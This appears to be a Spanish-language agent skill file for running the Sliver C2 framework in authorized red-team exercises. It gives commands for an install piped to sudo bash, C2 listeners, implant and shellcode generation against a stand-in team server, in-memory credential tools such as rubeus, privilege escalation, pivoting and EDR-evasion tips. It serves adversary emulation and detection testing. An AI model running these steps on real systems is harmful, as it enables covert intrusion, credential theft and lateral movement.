---
name: operar-sliver-c2
description: Despliega un servidor Sliver C2 y listeners mTLS, genera implantes y
  beacons multiplataforma y ejecuta tareas de post-explotación, pivoteo y herramientas
  BOF/.NET mediante el Armory para emulación de adversarios. Úsalo durante ejercicios
  de red team autorizados y sujetos a reglas de enfrentamiento que requieran un ciclo
  de vida C2 completo de código abierto que abarque configuración del servidor, generación
  de implantes y técnicas de post-explotación.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- comando-y-control
- sliver
- emulacion-de-adversarios
- implante
- post-explotacion
- pivoteo
- mtls
nist_csf:
- DE.CM-01
mitre_attack:
- T1071.001
---

# Operación de Sliver C2

> **Aviso legal:** Esta habilidad está destinada únicamente a pruebas de seguridad autorizadas, ejercicios de red team y fines educativos. Operar un marco de comando y control contra sistemas que no te pertenecen o sin autorización explícita por escrito es ilegal y puede violar leyes de fraude informático, interceptación y abuso. Trabaja siempre bajo un documento firmado de reglas de enfrentamiento (rules of engagement).

## Descripción general

Sliver es un marco de comando y control (C2) y emulación de adversarios multiplataforma y de código abierto desarrollado por BishopFox (https://github.com/BishopFox/sliver). Está escrito en Go y es ampliamente utilizado por equipos de red team como una alternativa moderna y abierta a marcos comerciales como Cobalt Strike. Sliver admite dos modelos de interacción con implantes: **sesiones** (interactivas, en tiempo real) y **beacons** (comunicación asíncrona con jitter configurable), y habla C2 sobre Mutual TLS (mTLS), WireGuard, HTTP(S) y DNS. Cada implante se compila dinámicamente con claves de cifrado asimétricas únicas por binario, por lo que no hay dos implantes que compartan firmas estáticas.

Sliver también incluye un **armory**: un gestor de alias y extensiones que instala herramientas de terceros como Beacon Object Files (BOF) y ensamblados .NET (por ejemplo, `sharpdpapi`, `seatbelt`, `rubeus`) para ejecución en memoria. Dado que Sliver ha sido adoptado por actores de amenazas reales (documentado por Cybereason, Microsoft y otros), utilizarlo durante ejercicios autorizados resulta valioso tanto para emular tácticas realistas como para validar que los controles defensivos (EDR, detección de red, monitoreo DNS) detecten sus canales C2. Esta habilidad cubre el despliegue del servidor, la generación de implantes, la gestión de listeners, la post-explotación y el pivoteo a través de hosts comprometidos.

## Cuándo utilizarlo

- Al realizar un ejercicio de red team autorizado que requiera un canal C2 resiliente y multiprotocolo
- Al emular las TTP de un actor de amenazas específico que utilice Sliver (según informes CTI) durante un ejercicio de purple team
- Al validar que el EDR y el monitoreo de red detecten beaconing por mTLS/HTTPS/DNS
- Al demostrar el impacto de post-explotación y movimiento lateral para un informe

## Requisitos previos

- Un host Linux dedicado como redirector o team server (el servidor Sliver se ejecuta en Linux/macOS/Windows; Linux es el estándar)
- Acceso root o sudo para enlazar puertos privilegiados (443/53) e instalar el demonio multijugador
- Conectividad de red entrante/saliente acorde al protocolo C2 elegido
- Familiaridad con Active Directory y conceptos de post-explotación
- Autorización firmada / reglas de enfrentamiento

Instala el servidor Sliver con el comando oficial o descarga los binarios de la versión publicada:

```bash
# Official installer (downloads latest sliver-server + client)
curl https://sliver.sh/install | sudo bash

# Or download specific release binaries from GitHub
wget https://github.com/BishopFox/sliver/releases/latest/download/sliver-server_linux
wget https://github.com/BishopFox/sliver/releases/latest/download/sliver-client_linux
chmod +x sliver-server_linux sliver-client_linux
```

## Objetivos

- Iniciar la consola del servidor Sliver y operar en modo individual o multijugador
- Levantar listeners C2 por mTLS, HTTPS y DNS
- Generar implantes de sesión y beacon para múltiples sistemas operativos y arquitecturas
- Preparar (stage) implantes y alojarlos para su entrega
- Interactuar con callbacks, ejecutar post-explotación y extraer credenciales
- Instalar y ejecutar extensiones del armory (BOF y ensamblados .NET)
- Pivotar a través de un host comprometido hacia redes segmentadas

## Mapeo a MITRE ATT&CK

| ID | Técnica | Uso en esta habilidad |
|----|-----------|-------------------|
| T1071.001 | Application Layer Protocol: Web Protocols | Los listeners HTTP(S) de Sliver mezclan el tráfico del implante con tráfico web normal |

Técnicas relacionadas ejercitadas en el flujo de trabajo:

| ID | Técnica |
|----|-----------|
| T1572 | Protocol Tunneling (túneles WireGuard / pivotes) |
| T1090.001 | Internal Proxy (pivotes de Sliver) |
| T1059 | Command and Scripting Interpreter (`execute-assembly` / shell del implante) |
| T1620 | Reflective Code Loading (ejecución .NET en memoria) |

## Flujo de trabajo

### Paso 1: Iniciar la consola del servidor Sliver

Ejecuta el servidor de forma interactiva para abrir la consola del operador:

```bash
sudo ./sliver-server
```

Dentro de la consola `sliver >`, confirma la versión y consulta la ayuda:

```
sliver > version
sliver > help
```

### Paso 2: (Opcional) Configurar el modo multijugador para un equipo

En el servidor, genera una configuración de operador e inicia el listener multijugador:

```
sliver > new-operator --name operator1 --lhost teamserver.example.com --save ./operator1.cfg
sliver > multiplayer --lport 31337
```

Distribuye `operator1.cfg` a los compañeros, quienes lo importan con el cliente independiente:

```bash
./sliver-client import ./operator1.cfg
./sliver-client
```

### Paso 3: Iniciar listeners C2

Inicia uno o más listeners. mTLS es el más robusto; HTTPS se camufla con tráfico web; DNS es la salida más sigilosa en redes restrictivas:

```
# Mutual TLS listener on 443
sliver > mtls --lport 443

# HTTPS listener (serves on 443 by default; supports custom certs)
sliver > https --lport 443

# Plain HTTP (useful behind a TLS-terminating redirector)
sliver > http --lport 80

# DNS listener for a delegated zone you control
sliver > dns --domains c2.example.com. --lport 53

# View running listeners / background jobs
sliver > jobs
```

### Paso 4: Generar implantes

Genera un implante de sesión apuntando a tu endpoint mTLS:

```
sliver > generate --mtls teamserver.example.com:443 --os windows --arch amd64 --format exe --save /tmp/
```

Genera un **beacon** con jitter para una operación asíncrona y con menos ruido:

```
sliver > generate beacon --mtls teamserver.example.com:443 --os windows --arch amd64 --seconds 60 --jitter 30 --save /tmp/
```

Otros formatos y canales útiles:

```
# HTTPS beacon, shellcode format for injection
sliver > generate beacon --http teamserver.example.com --os windows --arch amd64 --format shellcode --save /tmp/

# DNS implant for egress-restricted targets
sliver > generate --dns c2.example.com. --os windows --format exe --save /tmp/

# Linux/macOS ELF/Mach-O implants
sliver > generate --mtls teamserver.example.com:443 --os linux --arch amd64 --format elf --save /tmp/

# List and remove generated implant builds
sliver > implants
sliver > implants rm IMPLANT_NAME
```

### Paso 5: Preparar implantes con stagers (opcional)

Aloja un stager para entregas con límite de tamaño. Primero inicia un stage listener y luego genera un stager compatible:

```
sliver > profiles new --mtls teamserver.example.com:443 --format shellcode --os windows --arch amd64 win-stage
sliver > stage-listener --url tcp://teamserver.example.com:8443 --profile win-stage
sliver > generate stager --lhost teamserver.example.com --lport 8443 --arch amd64 --format c
```

### Paso 6: Interactuar con callbacks

Cuando un implante se comunique, lístalo y selecciónalo:

```
# Interactive sessions
sliver > sessions
sliver > use SESSION_ID

# Asynchronous beacons
sliver > beacons
sliver > use BEACON_ID
```

Dentro de una sesión interactiva, ejecuta los comandos principales de post-explotación:

```
sliver (SESSION) > info
sliver (SESSION) > whoami
sliver (SESSION) > getprivs
sliver (SESSION) > ls
sliver (SESSION) > netstat
sliver (SESSION) > ps -T            # show injected/protected processes
sliver (SESSION) > screenshot
sliver (SESSION) > execute -o whoami /all
```

Obtén una shell del sistema o ejecuta un comando sin lanzar un `cmd.exe` ruidoso:

```
sliver (SESSION) > shell            # full interactive shell (noisy; use sparingly)
sliver (SESSION) > execute -o ipconfig /all
```

### Paso 7: Escalada de privilegios y acceso a credenciales

```
# Migrate into another process / impersonate
sliver (SESSION) > migrate PID
sliver (SESSION) > make-token -u DOMAIN\\user -p Password123
sliver (SESSION) > getsystem        # attempt SYSTEM via service/named-pipe

# Run .NET tooling in memory (after armory install, see Step 8)
sliver (SESSION) > rubeus triage
sliver (SESSION) > seatbelt -group=system
```

### Paso 8: Instalar y ejecutar extensiones del armory

El armory instala BOF y ensamblados .NET para su uso en memoria:

```
sliver > armory                     # list available packages
sliver > armory install all         # or: armory install rubeus / sharpdpapi / etc.
sliver > armory update
```

Una vez instalado, el alias o extensión queda disponible dentro de la sesión como un comando nativo:

```
sliver (SESSION) > sharp-dpapi triage
sliver (SESSION) > sa-whoami        # SA = situational awareness BOFs
sliver (SESSION) > inline-execute-assembly /opt/tools/Seatbelt.exe -group=all
```

### Paso 9: Pivotar hacia redes segmentadas

Sliver admite pivotes por named-pipe y TCP además de SOCKS y reenvío de puertos:

```
# Start a SOCKS5 proxy over the implant for proxychains-driven tools
sliver (SESSION) > socks5 start --port 1081

# Local/reverse port forwards
sliver (SESSION) > portfwd add --bind 127.0.0.1:3389 --remote 10.0.5.20:3389

# TCP pivot listener on the beachhead so deeper implants chain through it
sliver (SESSION) > pivots tcp --bind 0.0.0.0:9898
sliver > generate --tcp-pivot 10.0.5.10:9898 --os windows --format exe --save /tmp/
sliver (SESSION) > pivots                # list active pivot graph
```

### Paso 10: Limpieza

Elimina implantes, cierra sesiones y detén los listeners al finalizar el ejercicio:

```
sliver (SESSION) > kill              # terminate the implant cleanly
sliver > jobs -k JOB_ID             # stop a specific listener
sliver > implants rm IMPLANT_NAME
```

## Herramientas y recursos

| Recurso | Propósito | Enlace |
|----------|---------|------|
| Sliver (BishopFox) | Código fuente y versiones del marco C2 | https://github.com/BishopFox/sliver |
| Sliver Wiki | Documentación oficial | https://github.com/BishopFox/sliver/wiki |
| Sitio de documentación de Sliver | Documentación migrada | https://sliver.sh/docs |
| Sliver Armory | Índice de paquetes de extensiones y alias | https://github.com/sliverarmory |
| MITRE ATT&CK T1071.001 | Técnica Web Protocols | https://attack.mitre.org/techniques/T1071/001/ |

## Consideraciones de OPSEC y detección

| Canal | Se mezcla con | Oportunidad de detección para el defensor |
|---------|-------------|-------------------------------|
| mTLS (443) | Tráfico TLS | Huella digital JA3/JA3S, anomalías en certificados autofirmados |
| HTTPS | Navegación web | Periodicidad de beaconing, perfilado de URI/User-Agent |
| DNS | Resolución DNS | Consultas de subdominios largos o de alta entropía, volumen TXT |
| WireGuard | Tráfico VPN | Túneles UDP inesperados desde estaciones de trabajo |

- Prefiere **beacons con jitter** sobre sesiones interactivas para reducir la regularidad temporal.
- Evita `shell`: lanza procesos hijos `cmd.exe`/`powershell.exe` que el EDR marca; prefiere `execute` y ensamblados en línea.
- Utiliza redirectores (nginx/Apache) delante de los listeners HTTP(S) para no exponer nunca la IP del team server.

## Criterios de validación

- [ ] La consola del servidor Sliver inicia y `version` informa la compilación instalada
- [ ] Al menos un listener (mTLS/HTTPS/DNS) está activo y visible en `jobs`
- [ ] Se han generado un implante de sesión y un beacon para el SO/arquitectura objetivo
- [ ] Un implante devuelve callback y aparece en `sessions`/`beacons`
- [ ] Los comandos de post-explotación (`info`, `whoami`, `screenshot`) se ejecutan correctamente
- [ ] Se instala y ejecuta en memoria una extensión del armory
- [ ] Se establece un proxy SOCKS o reenvío de puertos para pivoteo
- [ ] Implantes terminados, listeners detenidos y artefactos eliminados durante la limpieza
